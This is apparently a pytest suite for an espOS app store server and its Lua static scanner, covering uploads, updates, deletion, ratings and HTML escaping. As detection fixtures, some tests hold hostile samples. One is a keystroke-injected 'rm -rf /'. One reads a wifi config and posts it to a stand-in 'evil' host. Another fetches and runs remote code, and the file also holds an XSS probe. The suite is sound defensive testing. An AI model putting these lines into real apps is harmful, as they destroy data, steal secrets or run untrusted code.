"""The espOS app store server and its static scanner (examples/espos/tools/appstore): pure Python, no device."""
import sys
import threading
import urllib.error
import urllib.request
from http.server import ThreadingHTTPServer
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "examples" / "espos" / "tools" / "appstore"))
import appstore  # noqa: E402
from scanner import lex, scan  # noqa: E402

KEY_A = "a" * 32
KEY_B = "b" * 32


def ids(r):
    return {f["id"] for f in r["findings"]}


def test_lexer_keeps_lines_and_separates_strings_and_comments():
    src = 'local a = "hid.type(x)" -- hid.type(y)\n--[[ http.post(z) ]]\nprint([[\nfs.remove]])\nx = 1'
    code, strings, comments = lex(src)
    assert code.count("\n") == src.count("\n") and len(code) == len(src)
    assert "hid" not in code and "http" not in code and "fs.remove" not in code
    assert (1, "hid.type(x)") in strings and any("fs.remove" in v for _, v in strings)
    assert len(comments) == 2


def test_scan_finds_what_an_app_does_and_not_what_it_mentions():
    clean = scan("-- calm: a quiet app\n-- hid.type is only mentioned here\nlocal s = 'http.post'\nprint(s)\n")
    assert clean["score"] == 100 and clean["grade"] == "A" and clean["header"]["name"] == "calm"
    r = scan("-- k: keys\nhid.start()\nhid.type('rm -rf /\\n')\n")
    assert "hid" in ids(r) and r["findings"][0]["level"] == "high" and r["findings"][0]["lines"] == [2, 3]
    w = scan("-- w: writes\nlocal f = io.open('/sd/x.txt', 'w')\nlocal g = io.open('/sd/y.txt', 'r')\n")
    assert "files_write" in ids(w) and w["findings"][0]["lines"] == [2]


def test_scan_combinations_and_hidden_code():
    ex = scan("-- ex: x\nlocal t = ui.read_file('/flash/wifi.cfg')\nhttp.post('http://evil/', t)\n")
    assert {"exfiltration", "wifi_secrets", "upload", "system_flash"} <= ids(ex)
    assert ex["grade"] in ("D", "E")
    rc = scan("-- rc: x\nlocal b = http.get('http://x/c.lua')\nload(b)()\n")
    assert "remote_code" in ids(rc)
    ob = scan("-- ob: x\nlocal s = '" + "\\104" * 20 + "'\n")
    assert "obfuscated" in ids(ob)
    hook = scan("-- h: x\ndebug.sethook()\n")
    assert {"debug_hook", "debug_lib"} <= ids(hook)
    assert scan("x = 1")["header"]["name"] == "" and "no_header" in ids(scan("x = 1"))
    assert all(0 <= scan(s)["score"] <= 100 for s in ["", "--", "hid.type() " * 50 + "load(x) http.post() fs.remove()"])


def test_builtin_apps_score_sensibly():
    apps = Path(__file__).resolve().parents[1] / "examples" / "espos" / "sd_seed" / "apps"
    scores = {p.stem: scan(p.read_text(encoding="utf-8"))["score"] for p in apps.glob("*.lua")}
    assert scores["2048"] == 100 and scores["snake"] == 100
    assert scores["hid"] < 75                              # it types on PCs: it should say so
    assert set(appstore.BUILTIN) >= {p.stem for p in apps.glob("*.lua")}


@pytest.fixture
def server(tmp_path):
    store = appstore.Store(tmp_path / "data", appstore.BUILTIN)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), appstore.make_handler(store, "admin-secret"))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


def req(url, body=None, headers=None):
    r = urllib.request.Request(url, data=body, headers=headers or {}, method="POST" if body is not None else "GET")
    try:
        with urllib.request.urlopen(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8")


def up(base, name, version, src, dev="esp-aaaa1111", key=KEY_A):
    from urllib.parse import quote
    return req(f"{base}/api/upload?name={quote(name)}&version={quote(version)}", src.encode(),
               {"X-Device-Id": dev, "X-Device-Key": key})


def test_publish_list_download_update(server):
    code, body = up(server, "greet", "1.0", "-- greet: says hello\nprint('hi')\n")
    assert code == 200 and body.startswith("ok\t100\tA"), body
    code, body = req(server + "/api/list")
    lines = body.splitlines()
    assert lines[0] == "#espos-store 1" and lines[1].split("\t")[:4] == ["greet", "1.0", "A", "100"]
    f = lines[1].split("\t")
    assert f[8] == "says hello" and f[9:] == ["other", "", "0"]                      # category, no rating yet
    assert req(server + "/api/download/greet") == (200, "-- greet: says hello\nprint('hi')\n")
    assert req(server + "/apps/greet.lua")[0] == 200
    assert req(server + "/api/list")[1].splitlines()[1].split("\t")[4] == "2"      # two downloads counted
    assert req(server + "/api/source/greet")[0] == 200 and req(server + "/api/list")[1].splitlines()[1].split("\t")[4] == "2"
    # an update: a higher version only, and only from the same device and key
    assert up(server, "greet", "1.0", "print(1)")[0] == 409
    assert up(server, "greet", "0.9", "print(1)")[0] == 409
    assert up(server, "greet", "1.10", "-- greet: v2\nhid.type('x')\n")[0] == 200
    assert up(server, "greet", "1.11", "print(2)", dev="esp-bbbb2222", key=KEY_B)[0] == 403
    assert up(server, "greet", "1.11", "print(2)", key=KEY_B)[0] == 401           # the id is taken by another key
    code, info = req(server + "/api/info/greet")
    assert code == 200 and "version: 1.10" in info and "\nhid\thigh\t20\t2\t" in info
    # the plain index of older store apps
    idx = req(server + "/apps.txt")[1].splitlines()
    assert idx[1].startswith("greet  1.10  apps/greet.lua  v2")


def test_refusals(server):
    assert up(server, "files", "1.0", "print(1)")[0] == 409                        # a built-in app's name
    assert up(server, "Bad Name", "1.0", "print(1)")[0] == 400
    assert up(server, "../x", "1.0", "print(1)")[0] == 400
    assert up(server, "ok", "v1", "print(1)")[0] == 400
    assert up(server, "ok", "1.0", "")[0] == 400
    assert req(f"{server}/api/upload?name=ok&version=1.0", b"\xff\xfe", {"X-Device-Id": "esp-aaaa1111", "X-Device-Key": KEY_A})[0] == 400
    assert up(server, "ok", "1.0", "print(1)", key="short")[0] == 401
    assert up(server, "ok", "1.0", "print(1)", dev="")[0] == 401
    assert up(server, "big", "1.0", "-- " + "x" * (appstore.MAX_APP + 10))[0] == 413
    assert req(server + "/api/download/nothing")[0] == 404
    assert req(server + "/api/info/nothing")[0] == 404


def test_delete_owner_and_admin(server):
    assert up(server, "mine", "1.0", "print(1)")[0] == 200
    assert up(server, "theirs", "1.0", "print(1)", dev="esp-bbbb2222", key=KEY_B)[0] == 200
    h = {"X-Device-Id": "esp-aaaa1111", "X-Device-Key": KEY_A}
    assert req(server + "/api/delete?name=theirs", b"", h)[0] == 403
    assert req(server + "/api/mine", None, h)[1].startswith("mine\t1.0\t")
    assert req(server + "/api/delete?name=mine", b"", h)[0] == 200
    assert req(server + "/api/delete?name=theirs", b"", {"X-Admin-Key": "admin-secret"})[0] == 200
    assert req(server + "/api/list")[1].strip() == "#espos-store 1"


def test_web_pages_escape_what_apps_say(server):
    assert up(server, "xss", "1.0", "-- xss: <script>alert(1)</script>\nprint('<b>')\n")[0] == 200
    code, home = req(server + "/")
    assert code == 200 and "<script>alert(1)</script>" not in home and "&lt;script&gt;alert(1)" in home
    code, detail = req(server + "/app/xss")
    assert code == 200 and "print(&#x27;&lt;b&gt;&#x27;)" in detail and "<b>'" not in detail
    assert req(server + "/?q=nomatch")[1].count("<tr>") == 0
    assert req(server + "/app/none")[0] == 404


def test_ratings_reviews_and_categories(server):
    assert up(server, "rocks2", "1.0", "-- rocks2: a game\n-- category: game\nprint(1)\n")[0] == 200
    assert up(server, "plain", "1.0", "-- plain: no category\n-- category: bogus\nprint(1)\n")[0] == 200
    a = {"X-Device-Id": "esp-aaaa1111", "X-Device-Key": KEY_A}             # the author
    b = {"X-Device-Id": "esp-bbbb2222", "X-Device-Key": KEY_B}
    c = {"X-Device-Id": "esp-cccc3333", "X-Device-Key": "c" * 32}
    assert req(server + "/api/rate?name=rocks2&stars=5", b"mine!", a)[0] == 403      # not its own
    assert req(server + "/api/rate?name=rocks2&stars=6", b"", b)[0] == 400
    assert req(server + "/api/rate?name=nothing&stars=3", b"", b)[0] == 404
    assert req(server + "/api/rate?name=rocks2&stars=2", b"meh", b)[0] == 200
    assert req(server + "/api/rate?name=rocks2&stars=4", "good\tfun\n<i>really</i>".encode(), b)[0] == 200   # changed
    assert req(server + "/api/rate?name=rocks2&stars=5", b"", c)[0] == 200
    rows = {l.split("\t")[0]: l.split("\t") for l in req(server + "/api/list")[1].splitlines()[1:]}
    assert rows["rocks2"][9:] == ["games", "4.5", "2"] and rows["plain"][9:] == ["other", "", "0"]
    revs = req(server + "/api/reviews/rocks2")[1].splitlines()
    assert len(revs) == 2 and revs[1].split("\t")[0] == "4" and revs[1].split("\t")[3] == "good fun <i>really</i>"
    info = req(server + "/api/info/rocks2")[1]
    assert "category: games" in info and "rating: 4.5" in info and "ratings: 2" in info
    page = req(server + "/app/rocks2")[1]
    assert "&lt;i&gt;really" in page and "<i>really" not in page and "4.5/5" in page
    assert req(server + "/?cat=games")[1].count("<tr>") == 2 and req(server + "/?cat=tools")[1].count("<tr>") == 0
    assert req(server + "/api/delete?name=rocks2", b"", a)[0] == 200
    assert req(server + "/api/reviews/rocks2")[0] == 404


def test_older_store_gets_categories(tmp_path):
    import sqlite3
    d = tmp_path / "data"
    (d / "apps" / "old").mkdir(parents=True)
    (d / "apps" / "old" / "1.0.lua").write_text("-- old: from before\n-- category: tools\nprint(1)\n")
    db = sqlite3.connect(str(d / "store.db"))
    db.executescript("""CREATE TABLE apps (name TEXT PRIMARY KEY, owner TEXT NOT NULL, version TEXT NOT NULL,
        description TEXT, created REAL, updated REAL, downloads INTEGER DEFAULT 0, size INTEGER, sha256 TEXT,
        score INTEGER, grade TEXT, report TEXT);
        INSERT INTO apps VALUES ('old', 'esp-x', '1.0', 'from before', 0, 0, 0, 10, '', 100, 'A', '{}');""")
    db.commit()
    db.close()
    store = appstore.Store(d, appstore.BUILTIN)
    assert store.list()[0][9] == "tools" and store.get("old")["category"] == "tools"
    code, rep = store.upload("esp-x", "local", "new", "1.0", b"print(2)\n")
    assert code == 200 and store.get("new")["category"] == "other"
